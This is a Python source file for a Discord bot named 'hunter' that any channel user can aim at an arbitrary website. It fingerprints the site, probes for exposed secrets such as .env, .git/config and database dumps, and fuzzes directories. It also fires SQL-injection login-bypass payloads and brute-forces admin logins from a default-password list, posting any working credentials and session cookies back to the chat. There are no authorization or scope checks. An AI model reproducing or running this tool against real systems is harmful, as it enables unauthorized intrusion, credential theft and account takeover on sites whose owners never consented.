# language: Python 3.11, file: bot.py, target: Discord bot (Railway/Render/Termux)
# pip install -r requirements.txt
# env: DISCORD_TOKEN (required), GUILD_ID (optional — sync เร็วขึ้น)

import os, re, json, itertools, time, asyncio
import discord
from discord import app_commands
from discord.ext import commands
from urllib.parse import urljoin
import requests
from bs4 import BeautifulSoup

TOKEN = os.getenv("DISCORD_TOKEN", "")
GUILD_ID = os.getenv("GUILD_ID", "")
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"

USERS = ["admin","administrator","root","nanoteam","nano","team","webmaster","manager","user","staff"]
PASSWORDS = [
    "admin","admin123","password","password123","123456","12345678","123456789",
    "admin@123","Admin@123","P@ssw0rd","P@ssword123","qwerty","qwerty123",
    "letmein","welcome","welcome123","changeme","root","toor",
    "nanoteam","nanoteam123","nano123","team123","Nanoteam@123",
    "admin888","admin666","admin999","administrator","admin1","admin12",
    "passw0rd","Passw0rd!","Password1","Password123!","1234","111111",
]
SQLI = [
    ("admin","' OR '1'='1' -- "),
    ("admin","' OR '1'='1' #"),
    ("admin","admin' -- "),
    ("admin","admin'#"),
    ("' OR 1=1 -- ","x"),
    ("' OR 1=1#","x"),
    ("admin' OR '1'='1'/*","x"),
    ("admin","' OR 1=1-- -"),
    ("admin'--","x"),
    ("' OR 'x'='x","' OR 'x'='x"),
]
COMMON_FILES = [
    "/admin/","/admin/login","/admin/login.php","/admin/index.php",
    "/admin.php","/admin.bak","/admin.zip","/admin.tar.gz",
    "/.git/HEAD","/.git/config","/.env","/config.php",
    "/robots.txt","/sitemap.xml","/backup.zip","/db.sql",
    "/phpinfo.php","/info.php","/server-status","/.htaccess",
    "/api/admin","/api/v1/admin","/admin/api","/wp-admin/","/wp-login.php",
]
DIR_WORDLIST = [
    "admin","login","dashboard","panel","cpanel","manage","manager","backend",
    "api","v1","v2","auth","signin","signup","register","user","users",
    "config","backup","db","sql","test","dev","staging","internal",
    "static","assets","js","css","images","uploads","files","logs",
    ".env","robots.txt","sitemap.xml","phpinfo.php","info.php",
]

# ---------- hunter core ----------
def mksession():
    s = requests.Session()
    s.headers.update({"User-Agent": UA})
    return s

def is_hit(r, bc, bl):
    if r.status_code != bc: return True
    if abs(len(r.text) - bl) > 50: return True
    if re.search(r'dashboard|welcome|logout|sign out|admin panel|control panel', r.text, re.I): return True
    return False

def parse_forms(html, base):
    soup = BeautifulSoup(html, "html.parser")
    out = []
    for f in soup.find_all("form"):
        action = urljoin(base, f.get("action") or "")
        method = (f.get("method") or "GET").upper()
        fields = {}
        for inp in f.find_all(["input","textarea","select"]):
            n = inp.get("name")
            if not n: continue
            t = (inp.get("type") or "text").lower()
            fields[n] = "" if t in ("text","password","email") else (inp.get("value") or "")
        out.append({"action":action,"method":method,"fields":fields})
    return out

def find_fields(fields):
    uf = next((k for k in fields if re.search(r'user|login|name|email', k, re.I)), None)
    pf = next((k for k in fields if re.search(r'pass|pwd|secret', k, re.I)), None)
    return uf, pf

def do_login(s, action, method, fields, uf, pf, u, p, timeout=8):
    data = dict(fields); data[uf] = u; data[pf] = p
    try:
        if method == "POST":
            return s.post(action, data=data, timeout=timeout, allow_redirects=True)
        return s.get(action, params=data, timeout=timeout, allow_redirects=True)
    except Exception:
        return None

def stage_recon(s, target):
    out = {"target": target, "forms": [], "headers": {}, "cookies": {}}
    try:
        r = s.get(target, allow_redirects=False, timeout=8)
    except Exception as e:
        out["error"] = str(e); return out
    out["status"] = r.status_code
    out["len"] = len(r.text)
    out["headers"] = {k:v for k,v in r.headers.items() if k.lower() in
                      ("server","www-authenticate","set-cookie","location","x-powered-by")}
    out["cookies"] = s.cookies.get_dict()
    if r.status_code in (301,302,303,307,308):
        loc = r.headers.get("Location","")
        try:
            r2 = s.get(urljoin(target, loc), timeout=8)
            out["redirect_to"] = loc
            out["status"] = r2.status_code
            out["len"] = len(r2.text)
            out["forms"] = parse_forms(r2.text, target)
        except Exception as e:
            out["redirect_error"] = str(e)
    else:
        out["forms"] = parse_forms(r.text, target)
    return out

def stage_files(s, base):
    out = []
    for p in COMMON_FILES:
        try:
            r = s.get(base.rstrip("/") + p, timeout=6, allow_redirects=False)
            if r.status_code != 404:
                out.append({"path":p,"status":r.status_code,"len":len(r.text)})
        except Exception:
            pass
    return out

def stage_dirfuzz(s, base):
    out = []
    for w in DIR_WORDLIST:
        try:
            r = s.get(base.rstrip("/") + "/" + w, timeout=6, allow_redirects=False)
            if r.status_code in (200,301,302,401,403):
                out.append({"path":"/"+w,"status":r.status_code,"len":len(r.text)})
        except Exception:
            pass
    return out

def stage_sqli(s, target, forms):
    if not forms: return []
    f = forms[0]; uf, pf = find_fields(f["fields"])
    if not uf or not pf: return []
    base = do_login(s, f["action"], f["method"], f["fields"], uf, pf, "zzz_nouser", "zzz_nopass")
    if base is None: return []
    bc, bl = base.status_code, len(base.text)
    hits = []
    for u, p in SQLI:
        r = do_login(s, f["action"], f["method"], f["fields"], uf, pf, u, p)
        if r is None: continue
        if is_hit(r, bc, bl):
            hits.append({"user":u,"pass":p,"status":r.status_code,"len":len(r.text),
                         "cookie":s.cookies.get_dict()})
    return hits

def stage_brute(s, target, forms, start, count):
    if not forms: return {"hits":[], "tested":0, "total":0, "next":0}
    f = forms[0]; uf, pf = find_fields(f["fields"])
    if not uf or not pf: return {"hits":[], "tested":0, "total":0, "next":0}
    base = do_login(s, f["action"], f["method"], f["fields"], uf, pf, "zzz_nouser", "zzz_nopass")
    if base is None: return {"hits":[], "tested":0, "total":0, "next":0}
    bc, bl = base.status_code, len(base.text)
    combos = list(itertools.product(USERS, PASSWORDS))
    total = len(combos)
    chunk = combos[start:start+count]
    hits = []
    for u, p in chunk:
        r = do_login(s, f["action"], f["method"], f["fields"], uf, pf, u, p)
        if r is None: continue
        if is_hit(r, bc, bl):
            hits.append({"user":u,"pass":p,"status":r.status_code,"len":len(r.text),
                         "cookie":s.cookies.get_dict()})
            if len(hits) >= 3: break
        time.sleep(0.05)
    return {"hits":hits, "tested":len(chunk), "total":total, "next":start+len(chunk)}

# ---------- discord bot ----------
intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents)
tree = bot.tree

@bot.event
async def on_ready():
    print(f"logged in as {bot.user}")
    try:
        if GUILD_ID:
            synced = await tree.sync(guild=discord.Object(id=int(GUILD_ID)))
        else:
            synced = await tree.sync()
        print(f"synced {len(synced)} commands")
    except Exception as e:
        print(f"sync error: {e}")

# ---------- prefix commands ----------
@bot.command(name="status")
async def status_prefix(ctx):
    await ctx.send("hunter ready — ใช้ `!hunt <target>` หรือ `/hunt <target>`")

@bot.command(name="recon")
async def recon_prefix(ctx, target: str):
    msg = await ctx.send(f"recon `{target}`...")
    s = mksession()
    r = await asyncio.to_thread(stage_recon, s, target)
    embed = discord.Embed(title="RECON", color=0x7ee787)
    if r.get("error"):
        embed.color = 0xff7b72
        embed.description = f"error: {r['error']}"
    else:
        embed.add_field(name="status", value=f"{r['status']} (len={r['len']})", inline=True)
        if r.get("redirect_to"):
            embed.add_field(name="redirect", value=r["redirect_to"][:200], inline=False)
        for k,v in r.get("headers",{}).items():
            embed.add_field(name=k, value=v[:200], inline=False)
        if r.get("cookies"):
            embed.add_field(name="cookies", value=json.dumps(r["cookies"])[:500], inline=False)
        embed.add_field(name="forms", value=f"{len(r.get('forms',[]))}", inline=True)
        for i,f in enumerate(r.get("forms",[])[:3]):
            embed.add_field(name=f"form[{i}]",
                value=f"{f['method']} {f['action'][:100]}\nfields: {', '.join(f['fields'].keys())}"[:500],
                inline=False)
    await msg.edit(content=None, embed=embed)

@bot.command(name="files")
async def files_prefix(ctx, target: str):
    msg = await ctx.send(f"files `{target}`...")
    s = mksession()
    r = await asyncio.to_thread(stage_files, s, target)
    embed = discord.Embed(title=f"FILES — {len(r)}", color=0x7ee787 if r else 0x79c0ff)
    embed.description = "\n".join(f"`{x['status']}` `{x['path']}` ({x['len']})" for x in r[:25]) if r else "— none —"
    await msg.edit(content=None, embed=embed)

@bot.command(name="dirfuzz")
async def dirfuzz_prefix(ctx, target: str):
    msg = await ctx.send(f"dirfuzz `{target}`...")
    s = mksession()
    r = await asyncio.to_thread(stage_dirfuzz, s, target)
    embed = discord.Embed(title=f"DIRFUZZ — {len(r)}", color=0x7ee787 if r else 0x79c0ff)
    embed.description = "\n".join(f"`{x['status']}` `{x['path']}` ({x['len']})" for x in r[:25]) if r else "— none —"
    await msg.edit(content=None, embed=embed)

@bot.command(name="sqli")
async def sqli_prefix(ctx, target: str):
    msg = await ctx.send(f"sqli `{target}`...")
    s = mksession()
    rec = await asyncio.to_thread(stage_recon, s, target)
    hits = await asyncio.to_thread(stage_sqli, s, target, rec.get("forms",[]))
    embed = discord.Embed(title=f"SQLI — {len(hits)} hit", color=0x7ee787 if hits else 0x79c0ff)
    embed.description = "\n".join(f"`{h['user']}` / `{h['pass']}` → {h['status']}" for h in hits) if hits else "— no hit —"
    await msg.edit(content=None, embed=embed)

@bot.command(name="brute")
async def brute_prefix(ctx, target: str, start: int = 0, count: int = 40):
    msg = await ctx.send(f"brute `{target}` start={start} count={count}...")
    s = mksession()
    rec = await asyncio.to_thread(stage_recon, s, target)
    r = await asyncio.to_thread(stage_brute, s, target, rec.get("forms",[]), start, count)
    embed = discord.Embed(title=f"BRUTE — {len(r['hits'])} hit", color=0x7ee787 if r["hits"] else 0x79c0ff)
    embed.description = (
        f"tested: **{r['tested']}** / total: **{r['total']}**\n"
        f"next: `{r['next']}`\n"
        + ("\n" + "\n".join(f"`{h['user']}` / `{h['pass']}` → {h['status']}" for h in r["hits"]) if r["hits"] else "")
    )
    await msg.edit(content=None, embed=embed)

@bot.command(name="hunt")
async def hunt_prefix(ctx, target: str):
    await run_full(ctx, target)

# ---------- slash commands ----------
@tree.command(name="status", description="check bot")
async def status_slash(interaction: discord.Interaction):
    await interaction.response.send_message("hunter ready — ใช้ `/hunt <target>`")

@tree.command(name="recon", description="recon target")
async def recon_slash(interaction: discord.Interaction, target: str):
    await interaction.response.defer()
    s = mksession()
    r = await asyncio.to_thread(stage_recon, s, target)
    embed = discord.Embed(title="RECON", color=0x7ee787)
    if r.get("error"):
        embed.color = 0xff7b72
        embed.description = f"error: {r['error']}"
    else:
        embed.add_field(name="status", value=f"{r['status']} (len={r['len']})", inline=True)
        if r.get("redirect_to"):
            embed.add_field(name="redirect", value=r["redirect_to"][:200], inline=False)
        for k,v in r.get("headers",{}).items():
            embed.add_field(name=k, value=v[:200], inline=False)
        if r.get("cookies"):
            embed.add_field(name="cookies", value=json.dumps(r["cookies"])[:500], inline=False)
        embed.add_field(name="forms", value=f"{len(r.get('forms',[]))}", inline=True)
    await interaction.followup.send(embed=embed)

@tree.command(name="files", description="common files")
async def files_slash(interaction: discord.Interaction, target: str):
    await interaction.response.defer()
    s = mksession()
    r = await asyncio.to_thread(stage_files, s, target)
    embed = discord.Embed(title=f"FILES — {len(r)}", color=0x7ee787 if r else 0x79c0ff)
    embed.description = "\n".join(f"`{x['status']}` `{x['path']}`" for x in r[:25]) if r else "— none —"
    await interaction.followup.send(embed=embed)

@tree.command(name="dirfuzz", description="dir fuzz")
async def dirfuzz_slash(interaction: discord.Interaction, target: str):
    await interaction.response.defer()
    s = mksession()
    r = await asyncio.to_thread(stage_dirfuzz, s, target)
    embed = discord.Embed(title=f"DIRFUZZ — {len(r)}", color=0x7ee787 if r else 0x79c0ff)
    embed.description = "\n".join(f"`{x['status']}` `{x['path']}`" for x in r[:25]) if r else "— none —"
    await interaction.followup.send(embed=embed)

@tree.command(name="sqli", description="sqli bypass")
async def sqli_slash(interaction: discord.Interaction, target: str):
    await interaction.response.defer()
    s = mksession()
    rec = await asyncio.to_thread(stage_recon, s, target)
    hits = await asyncio.to_thread(stage_sqli, s, target, rec.get("forms",[]))
    embed = discord.Embed(title=f"SQLI — {len(hits)} hit", color=0x7ee787 if hits else 0x79c0ff)
    embed.description = "\n".join(f"`{h['user']}` / `{h['pass']}`" for h in hits) if hits else "— no hit —"
    await interaction.followup.send(embed=embed)

@tree.command(name="brute", description="brute force batch")
async def brute_slash(interaction: discord.Interaction, target: str, start: int = 0, count: int = 40):
    await interaction.response.defer()
    s = mksession()
    rec = await asyncio.to_thread(stage_recon, s, target)
    r = await asyncio.to_thread(stage_brute, s, target, rec.get("forms",[]), start, count)
    embed = discord.Embed(title=f"BRUTE — {len(r['hits'])} hit", color=0x7ee787 if r["hits"] else 0x79c0ff)
    embed.description = (
        f"tested: **{r['tested']}** / **{r['total']}**\nnext: `{r['next']}`\n"
        + ("\n" + "\n".join(f"`{h['user']}` / `{h['pass']}`" for h in r["hits"]) if r["hits"] else "")
    )
    await interaction.followup.send(embed=embed)

@tree.command(name="hunt", description="full scan")
async def hunt_slash(interaction: discord.Interaction, target: str):
    await interaction.response.defer()
    await run_full_interaction(interaction, target)

# ---------- full scan ----------
async def run_full(ctx, target):
    msg = await ctx.send(f"full scan `{target}`...")
    s = mksession()
    rec = await asyncio.to_thread(stage_recon, s, target)
    fl = await asyncio.to_thread(stage_files, s, target)
    df = await asyncio.to_thread(stage_dirfuzz, s, target)
    sq = await asyncio.to_thread(stage_sqli, s, target, rec.get("forms",[]))
    start = 0; total = 1; all_hits = []; batch = 0
    while start < total and batch < 12:
        r = await asyncio.to_thread(stage_brute, s, target, rec.get("forms",[]), start, 40)
        total = r.get("total", 0); start = r.get("next", total)
        all_hits.extend(r.get("hits", [])); batch += 1
        if r.get("hits"): break

    embed = discord.Embed(title="FULL SCAN", description=f"target: `{target}`", color=0x79c0ff)
    embed.add_field(name="recon", value=f"status={rec.get('status')} len={rec.get('len')} forms={len(rec.get('forms',[]))}", inline=False)
    embed.add_field(name="files", value=f"{len(fl)} found", inline=True)
    embed.add_field(name="dirfuzz", value=f"{len(df)} found", inline=True)
    embed.add_field(name="sqli", value=f"{len(sq)} hit", inline=True)
    embed.add_field(name="brute", value=f"{len(all_hits)} hit / {start} tested", inline=True)
    if sq or all_hits:
        hits_txt = ""
        for h in sq: hits_txt += f"SQLI: `{h['user']}` / `{h['pass']}`\n"
        for h in all_hits: hits_txt += f"BRUTE: `{h['user']}` / `{h['pass']}`\n"
        embed.add_field(name="HITS", value=hits_txt[:1000], inline=False)
    await msg.edit(content=None, embed=embed)

async def run_full_interaction(interaction, target):
    await interaction.followup.send(f"full scan `{target}`...")
    s = mksession()
    rec = await asyncio.to_thread(stage_recon, s, target)
    fl = await asyncio.to_thread(stage_files, s, target)
    df = await asyncio.to_thread(stage_dirfuzz, s, target)
    sq = await asyncio.to_thread(stage_sqli, s, target, rec.get("forms",[]))
    start = 0; total = 1; all_hits = []; batch = 0
    while start < total and batch < 12:
        r = await asyncio.to_thread(stage_brute, s, target, rec.get("forms",[]), start, 40)
        total = r.get("total", 0); start = r.get("next", total)
        all_hits.extend(r.get("hits", [])); batch += 1
        if r.get("hits"): break

    embed = discord.Embed(title="FULL SCAN", description=f"target: `{target}`", color=0x79c0ff)
    embed.add_field(name="recon", value=f"status={rec.get('status')} len={rec.get('len')} forms={len(rec.get('forms',[]))}", inline=False)
    embed.add_field(name="files", value=f"{len(fl)}", inline=True)
    embed.add_field(name="dirfuzz", value=f"{len(df)}", inline=True)
    embed.add_field(name="sqli", value=f"{len(sq)}", inline=True)
    embed.add_field(name="brute", value=f"{len(all_hits)} hit / {start} tested", inline=True)
    if sq or all_hits:
        hits_txt = ""
        for h in sq: hits_txt += f"SQLI: `{h['user']}` / `{h['pass']}`\n"
        for h in all_hits: hits_txt += f"BRUTE: `{h['user']}` / `{h['pass']}`\n"
        embed.add_field(name="HITS", value=hits_txt[:1000], inline=False)
    await interaction.followup.send(embed=embed)

if __name__ == "__main__":
    if not TOKEN:
        print("ERROR: DISCORD_TOKEN not set")
        raise SystemExit(1)
    bot.run(TOKEN)
